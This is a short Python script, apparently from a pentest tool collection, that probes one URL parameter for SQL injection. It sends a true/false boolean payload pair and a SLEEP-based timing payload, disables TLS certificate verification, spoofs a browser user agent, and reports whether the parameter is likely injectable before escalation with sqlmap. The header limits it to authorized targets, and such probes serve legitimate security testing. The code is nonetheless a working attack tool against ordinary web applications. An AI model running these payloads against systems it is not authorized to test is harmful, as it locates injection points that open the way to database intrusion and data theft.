# @name sqli_probe
# @lang python
# @tags web,injection,sqli,probe
# @risk high
# @purpose Boolean- and time-based SQLi oracle probe on a single parameter: compares a true/false pair and times a sleep payload. Minimal, non-destructive; confirms a candidate before you bring sqlmap. Authorized targets only.
# @params env URL=http(s)://host/path?p=val (required); PARAM=name (required); TIMEOUT=secs (default 15); SLEEP=secs for time test (default 5)
# @output jsonl
import json, os, sys, ssl, time, urllib.request, urllib.error, urllib.parse as up
def jline(**k): print(json.dumps(k, ensure_ascii=False), flush=True)
url = os.environ.get("URL") or (sys.argv[1] if len(sys.argv) > 1 else "")
param = os.environ.get("PARAM") or (sys.argv[2] if len(sys.argv) > 2 else "")
if not url or not param: jline(error="URL and PARAM required"); sys.exit(2)
timeout = float(os.environ.get("TIMEOUT", "15")); sleep = int(os.environ.get("SLEEP", "5"))
ua = os.environ.get("UA", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/157.0.0.0 Safari/537.36")
ctx = ssl.create_default_context(); ctx.check_hostname = False; ctx.verify_mode = ssl.CERT_NONE
parts = up.urlsplit(url); q = dict(up.parse_qsl(parts.query, keep_blank_values=True))
if param not in q: jline(error="param %r not in query string" % param); sys.exit(0)
base_val = q[param]
def req(val):
    q2 = dict(q); q2[param] = val
    u = up.urlunsplit((parts.scheme, parts.netloc, parts.path, up.urlencode(q2), parts.fragment))
    t0 = time.time()
    try:
        r = urllib.request.urlopen(urllib.request.Request(u, headers={"User-Agent": ua, "Connection": "close"}), timeout=timeout, context=ctx)
        b = r.read(500000); st = r.status
    except urllib.error.HTTPError as e:
        b = e.read(500000) if hasattr(e, "read") else b""; st = e.code
    except Exception as e:
        return None, None, None, str(e)
    return st, len(b), time.time() - t0, None
# Boolean pair: AND 1=1 (true) vs AND 1=2 (false)
bt = req(base_val + "' AND '1'='1")
bf = req(base_val + "' AND '1'='2")
base = req(base_val)
for label, r in (("baseline", base), ("true", bt), ("false", bf)):
    if r[0] is None: jline(test=label, error=r[3]); 
    else: jline(test=label, status=r[0], length=r[1], seconds=round(r[2], 2))
bool_signal = bt[1] is not None and bf[1] is not None and abs((bt[1] or 0) - (bf[1] or 0)) > 40
# Time-based
payload = base_val + "' AND SLEEP(%d)-- -" % sleep
tr = req(payload)
time_signal = tr[2] is not None and tr[2] >= sleep * 0.8
jline(test="time", status=tr[0], seconds=round(tr[2], 2) if tr[2] else None, payload_sleep=sleep)
jline(summary=True, param=param, boolean_candidate=bool_signal, time_candidate=time_signal,
      verdict="likely SQLi — confirm with sqlmap" if (bool_signal or time_signal) else "no signal (not proof of absence)")
